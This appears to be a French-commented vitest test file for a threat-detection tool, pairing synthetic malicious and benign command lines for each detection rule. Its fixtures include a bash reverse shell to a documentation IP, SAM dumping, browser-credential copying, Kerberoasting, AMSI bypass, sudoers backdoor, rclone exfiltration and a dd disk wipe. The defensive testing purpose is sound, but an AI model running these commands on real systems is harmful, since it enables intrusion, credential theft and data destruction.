/**
 * Règles étendues (cas positif ET négatif pour chacune), classification des menaces,
 * récapitulatif et cohérence du référentiel. Données entièrement synthétiques.
 */
import { describe, expect, it } from 'vitest';
import { analyze } from '../../src/application/analyze';
import { RULES } from '../../src/detection-rules/rules';
import { techniqueById } from '../../src/mitre/attack-subset';
import { FAMILIES, RULE_SIGNALS } from '../../src/threats/taxonomy';
import { file, load, OPTS } from '../helpers/pipeline';

interface Proc {
  name: string;
  path?: string;
  pid?: number;
  ppid?: number;
  commandLine?: string;
}
interface Rec {
  name?: string;
  classification?: string;
  severity?: string;
  filePath?: string;
  processes: Proc[];
}

async function run(recs: Rec[]) {
  const data = recs.map((r, i) => ({
    threatInfo: {
      threatId: `T${i}`,
      threatName: r.name ?? 'Synthetic.Test',
      classification: r.classification ?? 'Malware',
      identifiedAt: '2026-11-20T10:00:00Z',
      ...(r.filePath ? { filePath: r.filePath } : {})
    },
    severity: r.severity ?? 'Medium',
    agentRealtimeInfo: { agentComputerName: 'LAB-WS-001' },
    processes: r.processes
  }));
  const { files, records } = await load([file('t.json', JSON.stringify({ data }))]);
  return analyze(files, records, new Map(), new Set(), OPTS);
}

const ps = (commandLine: string, name = 'cmd.exe'): Proc[] => [{ name, pid: 10, commandLine }];

/** [règle, cas positif, cas négatif (proche mais bénin)] */
const CASES: readonly [string, Rec, Rec][] = [
  [
    'SIA-R014',
    {
      processes: [
        { name: 'cmd.exe', pid: 1, commandLine: 'whoami /all' },
        { name: 'net.exe', pid: 2, commandLine: 'net group "domain admins" /domain' },
        { name: 'nltest.exe', pid: 3, commandLine: 'nltest /dclist:lab.example' }
      ]
    },
    { processes: ps('whoami') }
  ],
  [
    'SIA-R015',
    { processes: ps('SharpHound.exe -c All', 'sharphound.exe') },
    { processes: ps('dir c:\\users') }
  ],
  ['SIA-R016', { processes: ps('nmap -sS 192.0.2.0/24', 'nmap.exe') }, { processes: ps('ping 192.0.2.1') }],
  [
    'SIA-R017',
    { processes: ps('reg save HKLM\\SAM C:\\temp\\s.hiv') },
    { processes: ps('reg query HKLM\\Software') }
  ],
  [
    'SIA-R018',
    { processes: ps('copy "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data" x') },
    { processes: ps('start chrome.exe') }
  ],
  [
    'SIA-R019',
    { processes: ps('Rubeus.exe kerberoast /outfile:h.txt', 'rubeus.exe') },
    { processes: ps('klist') }
  ],
  [
    'SIA-R020',
    { processes: ps('reg add HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command /d cmd.exe /f') },
    { processes: ps('start ms-settings:') }
  ],
  [
    'SIA-R021',
    { processes: ps('echo "lab ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers', 'bash') },
    { processes: ps('sudo apt update', 'bash') }
  ],
  [
    'SIA-R022',
    {
      processes: ps(
        'reg add "HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe" /v Debugger /d cmd.exe'
      )
    },
    { processes: ps('reg query HKLM\\Software\\Microsoft') }
  ],
  [
    'SIA-R023',
    { processes: ps('cp x.service /etc/systemd/system/x.service && systemctl enable x', 'bash') },
    { processes: ps('systemctl status sshd', 'bash') }
  ],
  ['SIA-R024', { processes: ps('net user support P@ss /add') }, { processes: ps('net user lab.user') }],
  [
    'SIA-R025',
    { processes: ps('powershell Add-MpPreference -ExclusionPath C:\\Users\\Public', 'powershell.exe') },
    { processes: ps('powershell Get-MpPreference', 'powershell.exe') }
  ],
  ['SIA-R026', { processes: ps('wevtutil cl Security') }, { processes: ps('wevtutil qe Security /c:5') }],
  [
    'SIA-R027',
    {
      processes: ps(
        'powershell [Ref].Assembly.GetType("System.Management.Automation.AmsiUtils")',
        'powershell.exe'
      )
    },
    { processes: ps('powershell Get-Process', 'powershell.exe') }
  ],
  [
    'SIA-R028',
    { processes: [{ name: 'svchost.exe', path: 'C:\\Users\\Public\\svchost.exe', pid: 4 }] },
    { processes: [{ name: 'svchost.exe', path: 'C:\\Windows\\System32\\svchost.exe', pid: 4 }] }
  ],
  [
    'SIA-R029',
    { processes: ps('bitsadmin /transfer j https://dl.example.test/a.exe C:\\temp\\a.exe', 'bitsadmin.exe') },
    { processes: ps('bitsadmin /list', 'bitsadmin.exe') }
  ],
  [
    'SIA-R030',
    { processes: ps('bash -i >& /dev/tcp/198.51.100.7/4444 0>&1', 'bash') },
    { processes: ps('bash -c "ls -la"', 'bash') }
  ],
  [
    'SIA-R031',
    { processes: ps('wmic process call create "cmd /c calc"', 'wmic.exe') },
    { processes: ps('wmic os get caption', 'wmic.exe') }
  ],
  [
    'SIA-R032',
    {
      processes: [
        { name: 'w3wp.exe', pid: 100 },
        { name: 'cmd.exe', pid: 101, ppid: 100, commandLine: 'cmd /c whoami' }
      ]
    },
    {
      processes: [
        { name: 'services.exe', pid: 100 },
        { name: 'cmd.exe', pid: 101, ppid: 100, commandLine: 'cmd /c echo' }
      ]
    }
  ],
  [
    'SIA-R033',
    {
      processes: [
        { name: 'AcroRd32.exe', pid: 200 },
        { name: 'powershell.exe', pid: 201, ppid: 200, commandLine: 'powershell -c x' }
      ]
    },
    {
      processes: [
        { name: 'AcroRd32.exe', pid: 200 },
        { name: 'notepad.exe', pid: 201, ppid: 200 }
      ]
    }
  ],
  [
    'SIA-R034',
    {
      processes: [
        {
          name: 'invoice.exe',
          path: 'C:\\Users\\u\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\AB12\\invoice.exe',
          pid: 5
        }
      ]
    },
    { processes: [{ name: 'app.exe', path: 'C:\\Program Files\\App\\app.exe', pid: 5 }] }
  ],
  [
    'SIA-R035',
    { processes: ps('psexec.exe \\\\LAB-SRV-002 -s cmd.exe', 'psexec.exe') },
    { processes: ps('ping LAB-SRV-002') }
  ],
  [
    'SIA-R036',
    { processes: [{ name: 'AnyDesk.exe', path: 'C:\\Users\\u\\Downloads\\AnyDesk.exe', pid: 6 }] },
    { processes: [{ name: 'Teams.exe', pid: 6 }] }
  ],
  [
    'SIA-R037',
    { processes: ps('ngrok tcp 3389', 'ngrok.exe') },
    { processes: ps('ssh lab@host.example.test', 'ssh') }
  ],
  [
    'SIA-R038',
    { processes: ps('rundll32 C:\\temp\\beacon.dll,StartW', 'rundll32.exe') },
    { processes: ps('rundll32 shell32.dll,Control_RunDLL', 'rundll32.exe') }
  ],
  [
    'SIA-R039',
    { processes: ps('rclone copy C:\\Finance remote:bucket', 'rclone.exe') },
    { processes: ps('robocopy C:\\a D:\\b', 'robocopy.exe') }
  ],
  [
    'SIA-R040',
    { processes: ps('powershell Get-Clipboard | Out-File c.txt', 'powershell.exe') },
    { processes: ps('powershell Get-Date', 'powershell.exe') }
  ],
  [
    'SIA-R041',
    { name: 'Ransom.LockBit', classification: 'Ransomware', processes: [] },
    { name: 'Generic.Adware', classification: 'PUA', processes: [] }
  ],
  [
    'SIA-R042',
    { processes: [{ name: 'net.exe', pid: 7, commandLine: 'net stop MSSQLSERVER /y' }] },
    { processes: [{ name: 'net.exe', pid: 7, commandLine: 'net start Spooler' }] }
  ],
  [
    'SIA-R043',
    { processes: ps('xmrig.exe -o stratum+tcp://pool.example.test:3333', 'xmrig.exe') },
    { processes: ps('python train.py', 'python.exe') }
  ],
  [
    'SIA-R044',
    { processes: ps('dd if=/dev/zero of=/dev/sda bs=1M', 'bash') },
    { processes: ps('dd if=/dev/zero of=/tmp/test.img bs=1M count=1', 'bash') }
  ],
  [
    'SIA-R045',
    { processes: ps('bcdedit /set {default} safeboot minimal', 'bcdedit.exe') },
    { processes: ps('bcdedit /enum', 'bcdedit.exe') }
  ],
  [
    'SIA-R046',
    { name: 'PUA.Toolbar', classification: 'PUA', processes: [] },
    { name: 'Trojan.Agent', classification: 'Trojan', processes: [] }
  ],
  [
    'SIA-R047',
    { processes: ps('Responder.py -I eth0', 'python3') },
    { processes: ps('python3 app.py', 'python3') }
  ],
  [
    'SIA-R048',
    { name: 'Worm.Autorun', classification: 'Worm', processes: [] },
    { name: 'Generic.Script', classification: 'Malware', processes: [] }
  ]
];

describe('règles étendues : cas positifs et négatifs', () => {
  it.each(CASES)('%s', async (id, pos, neg) => {
    const a = await run([pos, neg]);
    const hits = (uid: string): string[] =>
      a.findings.filter((f) => f.incidentUid === uid).map((f) => f.ruleId);
    const [i0, i1] = a.incidents;
    expect(hits(i0!.uid), `${id} doit se déclencher`).toContain(id);
    expect(hits(i1!.uid), `${id} ne doit pas se déclencher sur le cas bénin`).not.toContain(id);
  });
});

describe('cohérence du référentiel', () => {
  it('chaque règle a une couverture de test étendue ou historique et des métadonnées complètes', () => {
    const tested = new Set(CASES.map((c) => c[0]));
    for (const r of RULES) {
      const n = Number(r.id.slice(5));
      if (n >= 14) expect(tested.has(r.id), `${r.id} non testée`).toBe(true);
      expect(r.description.length).toBeGreaterThan(10);
      expect(r.limitations.length).toBeGreaterThan(5);
    }
  });

  it('toutes les techniques MITRE citées par les règles existent dans le référentiel local', () => {
    for (const r of RULES) for (const m of r.mitre) expect(techniqueById(m), `${r.id} → ${m}`).toBeDefined();
  });

  it('chaque règle alimente au moins une famille de menace', () => {
    for (const r of RULES) expect(RULE_SIGNALS[r.id]?.length, r.id).toBeGreaterThan(0);
  });

  it('les fiches sont complètes et ne recommandent aucune action dangereuse', () => {
    const forbidden = /(désactiv\w*|cré\w*\s+une\s+exclusion|lever\s+la\s+quarantaine|réinstaller)/i;
    for (const f of FAMILIES) {
      for (const k of ['definition', 'howItWorks', 'handling'] as const)
        expect(f[k].length).toBeGreaterThan(20);
      expect(f.impacts.length && f.toVerify.length && f.questions.length && f.artefacts.length).toBeTruthy();
      // Toute mention d'une action dangereuse doit être une interdiction explicite.
      for (const sentence of f.handling.split(/(?<=\.)\s/))
        if (forbidden.test(sentence))
          expect(sentence, f.id).toMatch(/ne jamais|ne pas|n’en recommande aucune|aucune/i);
    }
  });
});

describe('classification et récapitulatif', () => {
  it('scénario rançongiciel complet → famille rançongiciel, confiance élevée, priorité P1', async () => {
    const a = await run([
      {
        name: 'Ransom.Synthetic',
        classification: 'Ransomware',
        severity: 'High',
        filePath: 'C:\\Users\\Public\\Documents\\HOW_TO_DECRYPT.txt',
        processes: [
          { name: 'cmd.exe', pid: 1, commandLine: 'vssadmin delete shadows /all /quiet' },
          { name: 'net.exe', pid: 2, commandLine: 'net stop VeeamBackupSvc /y' }
        ]
      }
    ]);
    const th = a.threats.get(a.incidents[0]!.uid)!;
    expect(th.primary).toBe('ransomware');
    expect(th.confidence).toBe('high');
    expect(th.priority).toBe('P1');
    expect(th.certainty).toBe('deduced');
    expect(th.recap).toContain('Rançongiciel');
    expect(th.recap).toContain('LAB-WS-001');
    expect(th.recap).toContain('ne constitue pas une conclusion');
  });

  it('logiciel indésirable → PUP, priorité faible', async () => {
    const a = await run([{ name: 'PUA.Bundler', classification: 'PUA', severity: 'Low', processes: [] }]);
    const th = a.threats.get(a.incidents[0]!.uid)!;
    expect(th.primary).toBe('pup');
    expect(th.priority).toBe('P4');
  });

  it('sans indice → non classé, sans invention ; priorité issue de la sévérité source', async () => {
    const a = await run([{ name: 'Detection', classification: '', severity: 'High', processes: [] }]);
    const th = a.threats.get(a.incidents[0]!.uid)!;
    expect(th.primary).toBeNull();
    expect(th.priority).toBe('P2');
    expect(th.justification.join(' ')).toContain('non classé');
  });

  it('la gravité de la famille relève la priorité quand la source sous-estime', async () => {
    const a = await run([
      {
        name: 'Generic',
        classification: 'Suspicious',
        severity: 'Low',
        processes: ps('reg save HKLM\\SAM s.hiv')
      }
    ]);
    const th = a.threats.get(a.incidents[0]!.uid)!;
    expect(th.primary).toBe('credential-theft');
    expect(th.priority).toBe('P2');
    expect(th.priorityReason).toContain('estimée');
  });

  it('chaque incident du jeu de démonstration reçoit une qualification et un récapitulatif', async () => {
    const { demo } = await import('../helpers/pipeline');
    const { analysis } = await demo();
    for (const i of analysis.incidents) {
      const th = analysis.threats.get(i.uid)!;
      expect(th.recap.length).toBeGreaterThan(50);
      expect(['P1', 'P2', 'P3', 'P4']).toContain(th.priority);
    }
  });

  it('non-régression : famille attendue pour chaque scénario de démonstration', async () => {
    const { demo } = await import('../helpers/pipeline');
    const { analysis } = await demo();
    const fam = (name: string): string | null => {
      const i = analysis.incidents.find((x) => x.detectionName?.value === name)!;
      return analysis.threats.get(i.uid)!.primary;
    };
    const EXPECTED: [string, string][] = [
      ['Document Office lançant PowerShell encodé', 'phishing'],
      ['Agent de développement IA exécutant des commandes shell', 'ai-agent'],
      ['Vidage mémoire LSASS', 'credential-theft'],
      ['Suppression des clichés instantanés', 'ransomware'],
      ['Shell inversé sur serveur Linux', 'rat'],
      ['Kerberoasting avec Rubeus', 'credential-theft'],
      ['Web shell sur serveur IIS', 'exploit'],
      ['Exfiltration vers un stockage cloud (rclone)', 'exfiltration'],
      ['Outil de prise en main à distance installé par l’utilisateur', 'rmm'],
      ['Mineur de cryptomonnaie sur serveur', 'cryptominer'],
      ['Voleur d’informations ciblant les navigateurs', 'infostealer'],
      ['Mouvement latéral via PsExec', 'intrusion'],
      ['Tentative de neutralisation des protections', 'defense-evasion'],
      ['Raccourci piégé dans une image disque reçue par courriel', 'phishing'],
      ['Macro Excel lançant cmd', 'phishing']
    ];
    for (const [name, expected] of EXPECTED) expect(fam(name), name).toBe(expected);
  });
});

describe('règles étendues : coût borné sur entrées adverses (anti-ReDoS)', () => {
  it('8 000 caractères construits contre chaque motif sensible : < 3 s au total', async () => {
    const adversarial = [
      'grep ' + '-a '.repeat(2700) + 'x',
      'sc create ' + 'a '.repeat(4000) + 'binpath= ' + 'b'.repeat(3000),
      '!'.repeat(8000),
      'readme' + 'a'.repeat(8000),
      'diskpart ' + ' '.repeat(8000),
      'rm -rf ' + '-'.repeat(8000),
      'virtualalloc ' + 'x'.repeat(8000),
      'import socket ' + ' '.repeat(8000),
      'net user ' + 'a '.repeat(4000) + '/ad'
    ];
    const t0 = performance.now();
    await run(adversarial.map((c) => ({ processes: ps(c) })));
    expect(performance.now() - t0).toBeLessThan(3000);
  });
});
